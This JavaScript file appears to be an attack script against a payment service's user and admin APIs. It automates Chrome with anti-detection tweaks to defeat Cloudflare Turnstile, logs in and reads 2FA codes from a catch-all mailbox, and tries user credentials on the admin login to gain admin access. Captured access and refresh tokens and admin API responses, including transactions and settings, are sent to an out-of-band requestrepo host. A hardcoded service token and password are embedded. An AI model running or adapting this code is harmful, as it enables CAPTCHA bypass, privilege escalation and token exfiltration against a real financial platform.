// R15 Windows headed runner v7: with the verified user account (u33r719vc@sb9ews3i.requestrepo.com),
//   A) POST /api/auth/login (fresh Turnstile) -> capture access+refresh tokens (or 2FA code from requestrepo)
//   B) POST /admin/auth/login with same user creds -> see if admin auth unifies tables; handle 2FA if given
// Results via requestrepo /ts-cb?ev=... callbacks + stdout.
const OOB = 'https://sb9ews3i.requestrepo.com';
const RR_TOKEN = 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpYXQiOjE3OTgwNzM4MzYsImV4cCI6MTgyOTYwOTgzNiwic3ViZG9tYWluIjoic2I5ZXdzM2kifQ.c8LYoN5L9kgnhaWHfZh0FyhhotlTzsRCLAwvdYv0ouY';
const EMAIL = 'u33r719vc@sb9ews3i.requestrepo.com';
const PW = 'KemiPay!2026#u';
const fs = require('fs');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = [];
function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';

async function rrcb(ev, data) {
  try { await fetch(OOB + '/ts-cb?ev=' + ev + '&d=' + encodeURIComponent(String(data).slice(0, 3000)), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(10000) }); } catch (e) {}
}
function findChrome() {
  const c = process.platform === 'win32' ? ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'] : ['/usr/bin/google-chrome', '/usr/bin/chromium'];
  return c.find(x => fs.existsSync(x));
}
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inp = document.querySelector('input[name="cf-turnstile-response"]');
      let tr = '';
      try { tr = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      const v = (inp && inp.value) || '';
      if (v && v.length > 40) return v;
      if (tr && tr.length > 40) return tr;
      return '';
    });
  } catch (e) { return ''; }
}
async function poke(page) {
  try {
    const ifrs = await page.$$('iframe[src*="challenges.cloudflare.com"]');
    for (const el of ifrs) {
      const b = await el.boundingBox();
      if (b && b.width > 20) {
        for (const fx of [0.25, 0.5]) {
          const x = b.x + Math.min(b.width * fx, 80), y = b.y + b.height / 2;
          await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 });
          await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350);
        }
      }
    }
  } catch (e) {}
  for (const f of page.frames()) {
    if (!/challenges\.cloudflare\.com/.test(f.url())) continue;
    try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {}
  }
}
async function waitToken(page, budgetMs) {
  const t0 = Date.now(); let i = 0;
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const tok = await getToken(page);
    if (tok) return tok;
    if (i % 3 === 1) await poke(page);
  }
  return '';
}
async function freshToken(page) {
  try { await page.evaluate(() => { try { window.turnstile && window.turnstile.reset && window.turnstile.reset(); } catch (e) {} }); } catch (e) {}
  let t = await waitToken(page, 45000);
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitToken(page, 70000); }
  return t;
}
async function rr(pathq) {
  const r = await fetch('https://requestrepo.com' + pathq, { headers: { Authorization: 'Bearer ' + RR_TOKEN, 'User-Agent': UAW, Accept: 'application/json' }, signal: AbortSignal.timeout(20000) });
  const t = await r.text();
  try { return JSON.parse(t); } catch (e) { return { raw: t.slice(0, 400) }; }
}
async function readRRCode(tries, email, sinceEpoch) {
  for (let i = 0; i < tries; i++) {
    await sleep(3500);
    let res;
    try { res = await rr('/api/v2/requests?limit=1000'); } catch (e) { L('rr err ' + e.message); continue; }
    const reqs = res.requests || [];
    const sm = reqs.filter(x => x.type === 'smtp' && (x.date || 0) >= sinceEpoch - 15);
    for (const r of sm) {
      let full;
      try { full = await rr('/api/v2/requests/' + r._id); } catch (e) { continue; }
      const to = String(full.to || '');
      if (to.toLowerCase() !== email.toLowerCase()) continue;
      const body = String(full.text_body || '') + ' ' + String(full.html_body || '') + ' ' + String(full.data || '');
      const m = body.match(/\b(\d{6})\b/);
      L('rr poll ' + i + ' smtpNew=' + sm.length + ' to=' + to + ' subject=' + String(full.subject || '').slice(0, 50) + ' code=' + (m ? m[1] : 'none'));
      if (m) return { code: m[1], id: r._id, subject: String(full.subject || '') };
    }
    if (i % 2 === 0) L('rr poll ' + i + ' smtpNew=' + sm.length);
  }
  return null;
}
async function jpost(pathq, body, origin, token) {
  const h = { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': origin, 'Referer': origin + '/', 'User-Agent': UAW };
  if (token) h.Authorization = 'Bearer ' + token;
  const t1 = Date.now();
  const res = await fetch('https://secureapi.tazipay.com' + pathq, { method: 'POST', headers: h, body: JSON.stringify(body), signal: AbortSignal.timeout(20000) });
  const tx = await res.text();
  return { status: res.status, body: tx, ms: Date.now() - t1 };
}
async function jget(pathq, origin, token) {
  const h = { 'Accept': 'application/json', 'Origin': origin, 'Referer': origin + '/', 'User-Agent': UAW };
  if (token) h.Authorization = 'Bearer ' + token;
  const res = await fetch('https://secureapi.tazipay.com' + pathq, { headers: h, signal: AbortSignal.timeout(20000) });
  return { status: res.status, body: await res.text() };
}
(async () => {
  const puppeteer = require('puppeteer-core');
  const exe = findChrome();
  L('ENV ' + process.platform + ' ' + process.version + ' email=' + EMAIL);
  const out = { email: EMAIL };
  let browser;
  try {
    browser = await puppeteer.launch({
      executablePath: exe, headless: false, defaultViewport: null, protocolTimeout: 120000,
      args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'],
    });
    const page = await browser.newPage();
    try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    let tok = await waitToken(page, 80000);
    L('token1 len=' + tok.length + ' t=' + new Date().toISOString().slice(11, 19));

    // A) user login
    const tA = Math.floor(Date.now() / 1000);
    let a = await jpost('/api/auth/login', { email: EMAIL, password: PW, turnstileToken: tok }, 'https://tazipay.com');
    L('USER_LOGIN ' + a.status + ' ' + a.body.slice(0, 300) + ' (' + a.ms + 'ms)');
    out.user_login = { status: a.status, body: a.body.slice(0, 1200) };
    await rrcb('userlogin', a.status + ' ' + a.body.slice(0, 1200));
    let aj = {}; try { aj = JSON.parse(a.body); } catch (e) {}
    if (aj.tempToken || (a.status === 200 && /requires2FA":true/.test(a.body))) {
      const tt = aj.tempToken || '';
      const mail = await readRRCode(10, EMAIL, tA);
      out.mail = mail;
      if (mail) {
        const v = await jpost('/api/auth/verify-2fa', { tempToken: tt, code: mail.code }, 'https://tazipay.com');
        L('USER_VERIFY2FA ' + v.status + ' ' + v.body.slice(0, 300));
        out.user_verify2fa = { status: v.status, body: v.body.slice(0, 1200) };
        await rrcb('userverify2fa', v.status + ' ' + v.body.slice(0, 1500));
        try { const vj = JSON.parse(v.body); if (vj.accessToken) aj = vj; } catch (e) {}
      }
    }
    if (aj.accessToken) {
      out.user_access = aj.accessToken; out.user_refresh = aj.refreshToken || '';
      await rrcb('userjwt2', JSON.stringify({ accessToken: aj.accessToken, refreshToken: aj.refreshToken || '', source: 'login' }));
      const m = await jget('/api/auth/me', 'https://tazipay.com', aj.accessToken);
      L('ME2 ' + m.status + ' ' + m.body.slice(0, 200));
      out.me = { status: m.status, body: m.body.slice(0, 400) };
    }

    // B) admin login with same creds
    tok = await freshToken(page);
    const tB = Math.floor(Date.now() / 1000);
    let b = await jpost('/admin/auth/login', { email: EMAIL, password: PW, turnstileToken: tok }, 'https://systemcontrol.tazipay.com');
    L('ADMIN_LOGIN_USERCREDS ' + b.status + ' ' + b.body.slice(0, 300) + ' (' + b.ms + 'ms)');
    out.admin_login = { status: b.status, body: b.body.slice(0, 1200) };
    await rrcb('adminlogin', b.status + ' ' + b.body.slice(0, 1200));
    let bj = {}; try { bj = JSON.parse(b.body); } catch (e) {}
    if (bj.requires2FA || bj.tempToken) {
      const mail = await readRRCode(10, EMAIL, tB);
      out.mail2 = mail;
      if (mail && bj.tempToken) {
        const v = await jpost('/admin/auth/verify-2fa', { tempToken: bj.tempToken, code: mail.code }, 'https://systemcontrol.tazipay.com');
        L('ADMIN_VERIFY2FA ' + v.status + ' ' + v.body.slice(0, 300));
        out.admin_verify2fa = { status: v.status, body: v.body.slice(0, 1500) };
        await rrcb('adminverify2fa', v.status + ' ' + v.body.slice(0, 1500));
        try { const vj = JSON.parse(v.body); if (vj.accessToken) bj = vj; } catch (e) {}
      }
    }
    if (bj.accessToken) {
      out.admin_access = bj.accessToken; out.admin_refresh = bj.refreshToken || '';
      await rrcb('adminjwt', JSON.stringify({ accessToken: bj.accessToken, refreshToken: bj.refreshToken || '', email: EMAIL, source: 'adminlogin' }));
      for (const pth of ['/admin/auth/me', '/admin/chains', '/admin/settings', '/admin/currencies', '/admin/transactions?limit=50']) {
        const r = await jget(pth, 'https://systemcontrol.tazipay.com', bj.accessToken);
        L('ADM ' + pth + ' ' + r.status + ' ' + r.body.slice(0, 300));
        out['adm_' + pth.replace(/[^a-z]+/gi, '_')] = { status: r.status, len: r.body.length, body: r.body.slice(0, 3500) };
      }
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 250)); }
  try { if (browser) await browser.close(); } catch (e) {}
  const RES = { k: 'win7', out: out, log: LOG.slice(-50) };
  console.log('===R15RESULT===' + JSON.stringify(RES));
  await rrcb('done7', 'user_login=' + (out.user_login ? out.user_login.status : 0) + '&admin_login=' + (out.admin_login ? out.admin_login.status : 0));
})();
